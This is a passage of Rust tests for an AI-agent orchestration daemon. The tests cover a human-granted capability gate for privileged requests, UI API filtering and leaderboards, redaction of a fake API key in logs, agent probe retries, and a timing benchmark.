        h2.run_on(&h2.conn, NOVEL, &h2.repo("p"), &frontier_opts(), &branch_runner(HashMap::new(), None), Some(gate(vec![])));
        assert_eq!(packet(&h2)["agents_used"], 2); // two unknown-usage seeds already exhaust the budget: no expansion
    }

    // ---- grant capabilities: the privileged gate, resolved by a human grant, resubmitted on the retry chain -------------------
    #[test]
    fn grant_resubmission_joins_the_retry_chain() {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("p");
        let run = spine_runner("DONE", &[], None);
        let text = "deploy to production with the api secrets";
        let blocked = h.run(text, &proj, &Opts::default(), &run);
        assert!(blocked.state == "BLOCKED" && blocked.message.contains("privileged"), "{} {}", blocked.state, blocked.message);
        // daemon.grant(capabilities="required"): grant every missing capability, supersede the blocked mission, resubmit
        let caps = crate::security::required_capabilities(text);
        let scope = proj.canonicalize().unwrap().to_string_lossy().into_owned();
        for cap in &caps {
            if !crate::security::missing(&h.conn, std::slice::from_ref(cap), &scope, None).unwrap().is_empty() {
                crate::security::grant(&h.conn, "*", cap, &scope, Some(24.0), "sovereign").unwrap();
            }
        }
        let perms: Vec<String> = h.conn.prepare("SELECT capability FROM permissions WHERE revoked_at IS NULL").unwrap().query_map([], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect();
        assert!(perms.contains(&"deployment".to_string()) && perms.contains(&"secrets".to_string()), "{perms:?}");
        crate::states::transition(&h.conn, &blocked.mission_id, "CANCELLED", "superseded by a human grant", None).unwrap();
        let again = h.run(text, &proj, &Opts { approve: true, parent_mission_id: Some(blocked.mission_id.clone()), ..Default::default() }, &run);
        let parent: String = h.conn.query_row("SELECT parent_mission_id FROM missions WHERE mission_id=?", [&again.mission_id], |r| r.get(0)).unwrap();
        assert_eq!(parent, blocked.mission_id); // the grant resubmission joins the retry chain
        assert_ne!(again.state, "BLOCKED", "{}", again.message);
    }
}

mod uiapi_tests {
    use super::*;
    use crate::testutil::{agent, mem, verified_run};
    use crate::uiapi;
    use std::collections::HashSet;

    fn project(c: &Connection, name: &str, path: &str) -> String {
        let pid = db::new_id("prj");
        c.execute("INSERT INTO projects(project_id, path, name, stage, created_at, updated_at) VALUES (?,?,?,?,?,?)",
                  rusqlite::params![pid, path, name, "active_development", db::now(), db::now()]).unwrap();
        pid
    }

    fn mission(c: &Connection, pid: Option<&str>, origin: Option<&str>, state: &str, updated: Option<&str>) -> String {
        let (iid, mid) = (db::new_id("int"), db::new_id("mis"));
        let t = updated.map(String::from).unwrap_or_else(db::now);
        c.execute("INSERT INTO intents(intent_id, raw_request, desired_outcome, risk, project_id, origin, created_at) VALUES (?,?,?,?,?,?,?)",
                  rusqlite::params![iid, "do it", "do it", "low", pid, origin, t]).unwrap();
        c.execute("INSERT INTO missions(mission_id, intent_id, project_id, state, created_at, updated_at) VALUES (?,?,?,?,?,?)",
                  rusqlite::params![mid, iid, pid, state, t, t]).unwrap();
        mid
    }

    fn ids(c: &Connection, origin: &str) -> HashSet<String> {
        let sql = format!("SELECT m.mission_id FROM missions m JOIN intents i USING(intent_id) LEFT JOIN projects p ON p.project_id=m.project_id WHERE {}", uiapi::origin_sql(Some(origin)));
        c.prepare(&sql).unwrap().query_map([], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect()
    }

    #[test]
    fn origin_filter_hides_system_and_scratch_missions_by_default() {
        let c = mem();
        let real = project(&c, "app", "/Users/me/code/app");
        let scratch = project(&c, "app", "/private/tmp/scratch/app");
        let user = mission(&c, Some(&real), Some("notch"), "ARCHIVED", None);
        let replay = mission(&c, Some(&real), Some("replay"), "ARCHIVED", None);
        let legacy = mission(&c, None, None, "ARCHIVED", None);
        let temp = mission(&c, Some(&scratch), Some("api"), "ARCHIVED", None);
        let set = |v: &[&String]| v.iter().map(|s| s.to_string()).collect::<HashSet<_>>();
        assert_eq!(ids(&c, "user"), set(&[&user]));
        assert_eq!(ids(&c, "system"), set(&[&replay, &legacy, &temp]));
        assert_eq!(ids(&c, "all"), set(&[&user, &replay, &legacy, &temp]));
    }

    #[test]
    fn active_lists_running_work_with_subtasks_and_ignores_stale_ones() {
        let c = mem();
        let pid = project(&c, "app", "/Users/me/code/app");
        let run_m = mission(&c, Some(&pid), Some("api"), "RUNNING", None);
        let stale = mission(&c, Some(&pid), Some("api"), "VERIFYING", Some("2026-01-01T00:00:00.000000Z"));
        mission(&c, Some(&pid), Some("api"), "ARCHIVED", None);
        agent(&c, "a:m", 0);
        c.execute("INSERT INTO tasks(task_id, mission_id, bucket, description, created_at) VALUES ('t0',?,?,?,?)", rusqlite::params![run_m, "x", "plan", db::now()]).unwrap();
        c.execute("INSERT INTO tasks(task_id, mission_id, parent_task_id, bucket, description, created_at) VALUES ('t1',?,?,?,?,?)", rusqlite::params![run_m, "t0", "code_small_edit", "part one", db::now()]).unwrap();
        c.execute("INSERT INTO runs(run_id, mission_id, task_id, agent_id, started_at, status) VALUES ('r1',?,?,?,?,?)", rusqlite::params![run_m, "t1", "a:m", db::now(), "running"]).unwrap();
        let got = uiapi::active(&c, &[]).unwrap();
        let a = got["active"].as_array().unwrap();
        assert!(a.len() == 1 && a[0]["mission_id"] == json!(run_m) && a[0]["agent_id"] == "a:m", "{got}");
        let wf = &a[0]["workflow"];
        assert!(wf["subtasks"]["running"] == 1 && wf["steps"][0]["state"] == "running" && !a[0]["elapsed_s"].is_null(), "{wf}");
        let live: HashSet<String> = uiapi::active(&c, std::slice::from_ref(&stale)).unwrap()["active"].as_array().unwrap().iter().map(|m| m["mission_id"].as_str().unwrap().to_string()).collect();
        assert_eq!(live, HashSet::from([run_m, stale])); // a live job is always shown
    }

    #[test]
    fn projects_dedupe_hide_scratch_and_order_by_last_activity() {
        let c = mem();
        let a1 = project(&c, "alpha", "/Users/me/alpha");
        let a2 = project(&c, "alpha", "/Users/me/alpha-link"); // same repo, second id
        let b = project(&c, "beta", "/Users/me/beta");
        let scratch = project(&c, "scratch", "/private/tmp/x/scratch");
        mission(&c, Some(&b), Some("api"), "ARCHIVED", Some("2026-10-20T00:00:00.000000Z"));
        mission(&c, Some(&a2), Some("api"), "ARCHIVED", Some("2026-10-25T00:00:00.000000Z"));
        let got = uiapi::projects(&c, false, 50).unwrap();
        let ps = got["projects"].as_array().unwrap();
        assert_eq!(ps.iter().map(|p| p["name"].as_str().unwrap()).collect::<Vec<_>>(), ["alpha", "beta"]);
        assert!(!ps.iter().any(|p| p["project_id"] == json!(scratch)));
        assert!(ps[0]["project_id"] == json!(a2) && ps[0]["aliases"].as_array().unwrap().iter().map(|x| x["project_id"].clone()).eq([json!(a1)]), "{got}");
        assert_eq!(got["recent"][0], json!(a2));
        assert!(uiapi::projects(&c, true, 50).unwrap()["projects"].as_array().unwrap().iter().any(|p| p["temp"] == true));
    }

    #[test]
    fn tree_hides_temp_projects_unless_asked() {
        assert!(uiapi::is_temp("/private/tmp/x/scratchpad/d1") && uiapi::is_temp("/var/folders/ab/T/x"));
        assert!(!uiapi::is_temp("/Users/me/code/app"));
    }

    #[test]
    fn leaderboard_carries_both_scores_and_routed_to_and_model_history() {
        let h = h();
        let c = &h.conn;
        agent(c, "claude:default@sonnet", 0);
        c.execute("UPDATE agents SET model='sonnet' WHERE agent_id='claude:default@sonnet'", []).unwrap();
        for ok in [true, true, false] {
            verified_run(c, "claude:default@sonnet", "debugging", ok, Some(&json!({"total_tokens": 1000})), 1, None);
        }
        let row = &uiapi::leaderboard(c, &h.pt, Some("debugging"), 50, 0).unwrap()[0];
        assert!(row["agent_id"] == "claude:default@sonnet" && row["verified_samples"] == 3 && row["tokens_per_accepted"] == 1500, "{row}");
        assert!(row.get("external_score").is_some() && row["external_metric"] == "terminal_bench_40");
        let g = uiapi::leaderboard_buckets(c, &h.pt, Some("debugging"), 1).unwrap();
        let g = &g["buckets"][0];
        assert!(g["bucket"] == "debugging" && g["routed_to"][0]["agent_id"] == "claude:default@sonnet" && g["models"].as_array().unwrap().len() == 1, "{g}");
        let hist = uiapi::model_history(c, "claude", Some("sonnet"), 2, 0).unwrap();
        assert!(hist["total"] == 3 && hist["history"].as_array().unwrap().len() == 2 && hist["history"][0]["bucket"] == "debugging", "{hist}");
        assert!(uiapi::model_history(c, "nope", None, 50, 0).unwrap()["history"].as_array().unwrap().is_empty());
    }

    #[test]
    fn log_tail_is_human_readable_redacted_and_quiet_by_default() {
        let c = mem();
        let rec = |kind: &str, p: Value, mission: Option<&str>| {
            db::record_event(&c, kind, Some(&p), &db::EventRefs { mission_id: mission, ..Default::default() }, true).unwrap();
        };
        rec("intent.created", json!({"text": "fix it with key sk-ant-api03-abcdefghijklmnopqrstuvwxyz123456"}), None);
        rec("mission.transition", json!({"from": "PLANNED", "to": "RUNNING", "reason": ""}), Some("m1"));
        rec("skills.discovery", json!({"found": 3}), None);
        let got = uiapi::tail(&c, 10, 0, false).unwrap();
        let lines = got["lines"].as_array().unwrap();
        assert_eq!(lines.iter().map(|l| l["kind"].as_str().unwrap()).collect::<Vec<_>>(), ["intent.created", "mission.transition"]);
        assert!(lines[0]["message"].as_str().unwrap().starts_with("intent received") && !lines[0]["message"].as_str().unwrap().contains("sk-ant"));
        assert_eq!(lines[1]["message"], "executing");
        assert!(uiapi::tail(&c, 10, got["cursor"].as_i64().unwrap(), false).unwrap()["lines"].as_array().unwrap().is_empty());
        assert!(uiapi::tail(&c, 10, 0, true).unwrap()["lines"].as_array().unwrap().iter().any(|l| l["kind"] == "skills.discovery"));
    }
}

mod probe_tests {
    use super::*;
    use crate::orchestrator::probe;

    #[test]
    fn probe_records_one_round_trip_per_agent_and_retries_only_a_noncompliant_reply() {
        let h = h();
        h.agent("claude:default@haiku");
        h.agent("claude:default@sonnet");
        h.conn.execute("UPDATE agents SET version='1.0', model=substr(agent_id, instr(agent_id,'@')+1)", []).unwrap();
        let sonnet_calls = std::sync::atomic::AtomicUsize::new(0);
        let run = |s: &RunSpec| {
            if s.cmd.join(" ").contains("sonnet") {
                // first reply ignores the contract (noise), the second honours it
                if sonnet_calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst) == 0 {
                    return claude(&json!("Sure!"));
                }
            }
            claude(&json!({"STATUS": "DONE", "RESULT": "probe ok"}))
        };
        let out = probe(&h.conn, None, Some(&run), 30, 2).unwrap();
        assert!(out["claude:default@haiku"][0] == true && out["claude:default@haiku"][1]["attempts"] == 1, "{out}");
        assert!(out["claude:default@sonnet"][0] == true && out["claude:default@sonnet"][1]["attempts"] == 2, "{out}");
        let broken = |_: &RunSpec| Ok(Captured { code: 1, stdout: json!({"is_error": true, "result": "overloaded (529)"}).to_string(), stderr: String::new() });
        let out = probe(&h.conn, Some(&strs(&["claude:default@haiku"])), Some(&broken), 30, 1).unwrap();
        assert!(out["claude:default@haiku"][0] == false && out["claude:default@haiku"][1]["attempts"] == 1 && !out["claude:default@haiku"][1]["error"].is_null(), "{out}");
        assert!(out.get("claude:default@sonnet").is_none());
    }
}

mod bench {
    use super::*;

    /// `cd rust && cargo test --release --lib orchestrator_tests::bench -- --ignored --nocapture`; Python eşi rust/parity/orch_bench.py.
    #[test]
    #[ignore = "benchmark"]
    fn run_intent_overhead() {
        let h = h();
        h.agent("claude:default@haiku");
        let proj = h.repo("proj");
        let run = spine_runner("DONE", GREET, None);
        let go = |text: &str, o: &Opts| h.run(text, &proj, o, &run);
        let med = |mut v: Vec<f64>| { v.sort_by(|a, b| a.partial_cmp(b).unwrap()); v[v.len() / 2] };
        let ro: Vec<f64> = (0..30).map(|i| { let t = std::time::Instant::now(); go(&format!("summarize part {i} of app.py"), &Opts { verify_cmds: strs(&["test -f app.py"]), ..Default::default() }); t.elapsed().as_secs_f64() * 1e3 }).collect();
        let wr: Vec<f64> = (0..15).map(|i| { let t = std::time::Instant::now(); go(&format!("add a greeting function {i} to app.py"), &Opts { allow_write: true, verify_cmds: strs(&["grep -q greet app.py"]), ..Default::default() }); t.elapsed().as_secs_f64() * 1e3 }).collect();
        // where the write path spends its time (one worktree round trip, one check, one commit)
        let project = crate::workspace::Project::from_value(&crate::intent::resolve_project(&h.conn, &proj.to_string_lossy()).unwrap());
        let ms = |f: &mut dyn FnMut()| { let t = std::time::Instant::now(); f(); t.elapsed().as_secs_f64() * 1e3 };
        let mut wd = PathBuf::new();
        let prep = ms(&mut || wd = crate::workspace::prepare(&project, "bench_wt", true, "worktree", &h.settings.worktrees(), true, "HEAD").unwrap());
        std::fs::write(wd.join("app.py"), "def greet():\n    return 1\n").unwrap();
        let chg = ms(&mut || { crate::workspace::changes(&wd).unwrap(); });
        let chk = ms(&mut || { crate::verify::run_checks(&strs(&["grep -q greet app.py"]), &wd, 900, None, true).unwrap(); });
        let com = ms(&mut || { crate::workspace::commit_all(&wd, "x").unwrap(); });

        let gs: Vec<f64> = (0..50).map(|_| ms(&mut || { crate::workspace::git(&["status", "--porcelain", "--untracked-files=all"], Some(&wd)).unwrap(); })).collect();
        println!("git_status_ms_median={:.1}", med(gs));
        let rel = ms(&mut || crate::workspace::release(&project, &wd).unwrap());
        println!("prepare={prep:.1} changes={chg:.1} check={chk:.1} commit={com:.1} release={rel:.1}");
        println!("read_only_verified_ms_median={:.1} write_worktree_ms_median={:.1}", med(ro), med(wr));
    }
}
